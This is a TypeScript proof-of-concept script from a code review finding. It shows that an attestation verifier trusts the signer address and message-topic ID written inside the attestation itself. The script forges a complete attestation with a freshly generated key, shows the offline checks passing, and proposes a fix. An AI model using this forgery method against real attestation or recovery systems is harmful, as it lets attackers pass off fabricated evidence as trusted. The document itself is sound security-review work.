/**
 * PoC for review finding F-018 (CRITICAL): attestation verification is self-referential.
 *
 * packages/recovery/src/attest.ts (origin/main@d61c79f) verify() checks:
 *   1. evidence_hash: recompute sha256(canonicalJson(doc minus hash/signature/hcsReference))
 *   2. signature: recoverMessageAddress(evidenceHash, signature) === attestation.issuer.signer
 *   3. hcs_message: read attestation.hcsReference.topicId/sequenceNumber and compare
 *      attestationId/evidenceHash/signature
 *   4. every TxRef's status confirmed on the mirror node
 *   5. expiry
 *
 * Checks 2 and 3 compare against values INSIDE the attestation document itself:
 * `issuer.signer` is whatever the issuer wrote, and `hcsReference.topicId` is never compared
 * to Continuum's real topic (CONTINUUM_HCS_TOPIC_ID). Nothing anchors verification to any
 * Continuum-controlled value. So a forged attestation passes verify() end to end:
 *   - attacker writes any document, hashes it, signs with THEIR key, sets issuer.signer to
 *     their own address (checks 1, 2, 5 pass - demonstrated below, offline);
 *   - attacker creates their own HCS topic (~$0.01, anyone can) and posts the compact
 *     message with the matching attestationId/evidenceHash/signature (check 3 passes);
 *   - attacker references real testnet transactions with matching success/reverted status
 *     (check 4 passes).
 *
 * This file demonstrates the offline half: every check that does not need the network
 * passes for a 100% attacker-fabricated attestation.
 *
 * Fix: pin the expected attester (derive from CONTINUUM_ATTESTER_PK or read the published
 * `continuum.attestation-signer` ENS record) and pin hcsReference.topicId to
 * CONTINUUM_HCS_TOPIC_ID inside verify().
 *
 * Run: pnpm exec tsx docs/review/poc/forge-attestation.ts
 */
import { createRequire } from "node:module";
import { createHash } from "node:crypto";

const require = createRequire(new URL("../../packages/contracts/package.json", import.meta.url));
const { generatePrivateKey, privateKeyToAccount } = (await import(require.resolve("viem/accounts"))) as any;
const { recoverMessageAddress } = (await import(require.resolve("viem"))) as any;

// --- mirrors hashablePayload/canonicalJson in packages/recovery/src/attest.ts + shared/src/util.ts ---
function sortKeys(v: unknown): unknown {
  if (typeof v === "bigint") return v.toString();
  if (Array.isArray(v)) return v.map(sortKeys);
  if (v && typeof v === "object") {
    const out: Record<string, unknown> = {};
    for (const k of Object.keys(v as object).sort()) {
      const x = (v as Record<string, unknown>)[k];
      if (x !== undefined) out[k] = sortKeys(x);
    }
    return out;
  }
  return v;
}
const canonicalJson = (v: unknown) => JSON.stringify(sortKeys(v));
const sha256Hex = (s: string) => "0x" + createHash("sha256").update(s).digest("hex");
function hashablePayload(att: Record<string, unknown>): string {
  const clone = { ...att };
  delete clone.evidenceHash;
  delete clone.signature;
  delete clone.hcsReference;
  delete clone.erc8004FeedbackTx;
  return canonicalJson(clone);
}

// --- attacker fabricates the entire attestation ---
const attackerKey = generatePrivateKey();
const attacker = privateKeyToAccount(attackerKey);

const forged: Record<string, unknown> = {
  attestationId: "att_forged0000000001",
  agentId: "atlas",
  incidentId: "inc_forged000000001",
  testScenario: "credential_compromise",
  configurationHash: sha256Hex("attacker-chosen"),
  previousExecutionAccount: "0xC6fc8e13c08d040C910eFf1D63C17367926b06AA",
  replacementExecutionAccount: attacker.address, // attacker claims THEIR key is the new executor
  revocationTransaction: { network: "hedera-testnet", id: "0x" + "aa".repeat(32), url: "https://hashscan.io/testnet/transaction/0x" + "aa".repeat(32), status: "success" },
  replacementTransaction: { network: "hedera-testnet", id: "0x" + "bb".repeat(32), url: "https://hashscan.io/testnet/transaction/0x" + "bb".repeat(32), status: "success" },
  verificationTransaction: { network: "hedera-testnet", id: "0x" + "cc".repeat(32), url: "https://hashscan.io/testnet/transaction/0x" + "cc".repeat(32), status: "success" },
  rejectedOldAuthorityTransaction: { network: "hedera-testnet", id: "0x" + "dd".repeat(32), url: "https://hashscan.io/testnet/transaction/0x" + "dd".repeat(32), status: "reverted" },
  treasuryBalanceBefore: "4000000000",
  treasuryBalanceAfter: "3990000000",
  recoveryDurationMs: 42000,
  identityContinuityVerified: true,
  testResult: "passed",
  checks: [{ name: "everything", passed: true, detail: "trust me" }],
  issuer: { ensName: "continuum.example.eth", signer: attacker.address }, // attacker's own address
  issuedAt: new Date().toISOString(),
  expiresAt: new Date(Date.now() + 30 * 24 * 3600 * 1000).toISOString(),
  limitations: ["Forged by an attacker to demonstrate F-018."],
  evidenceHash: "",
};
forged.evidenceHash = sha256Hex(hashablePayload(forged));
const signature = await attacker.signMessage({ message: { raw: forged.evidenceHash } });
forged.signature = signature;
forged.hcsReference = {
  topicId: "0.0.9999999", // attacker-owned topic; verify() never compares it to Continuum's real topic
  sequenceNumber: 1,
  consensusTimestamp: "1796000000.000000000",
  url: "https://hashscan.io/testnet/topic/0.0.9999999",
};

// --- exactly the checks attest.ts verify() performs that do not need the network ---
const results: { check: string; passed: boolean }[] = [];
results.push({ check: "evidence_hash recompute matches", passed: sha256Hex(hashablePayload(forged)) === forged.evidenceHash });
const recovered = await recoverMessageAddress({ message: { raw: forged.evidenceHash }, signature });
results.push({ check: "signature recovers to issuer.signer", passed: recovered.toLowerCase() === (forged.issuer as any).signer.toLowerCase() });
results.push({ check: "expiry not lapsed", passed: Date.parse(forged.expiresAt as string) > Date.now() });

console.log("forged attestation: issuer.signer =", (forged.issuer as any).signer, "(attacker key, created this run)");
for (const r of results) console.log(`  [${r.passed ? "PASS" : "FAIL"}] ${r.check}`);

if (results.every((r) => r.passed)) {
  console.log(`
All offline checks in attestationService.verify() PASS for a fully attacker-fabricated
attestation. The remaining checks are equally satisfiable:
  - hcs_message: attacker posts the matching compact message to their OWN topic and points
    hcsReference.topicId at it (verify() never compares the topic to CONTINUUM_HCS_TOPIC_ID);
  - tx refs: attacker references real testnet txs with matching success/reverted status.
=> verify() returns valid=true for a forgery. CRITICAL.`);
  process.exit(0);
} else {
  console.log("PoC did not reproduce; the finding may be fixed.");
  process.exit(1);
}
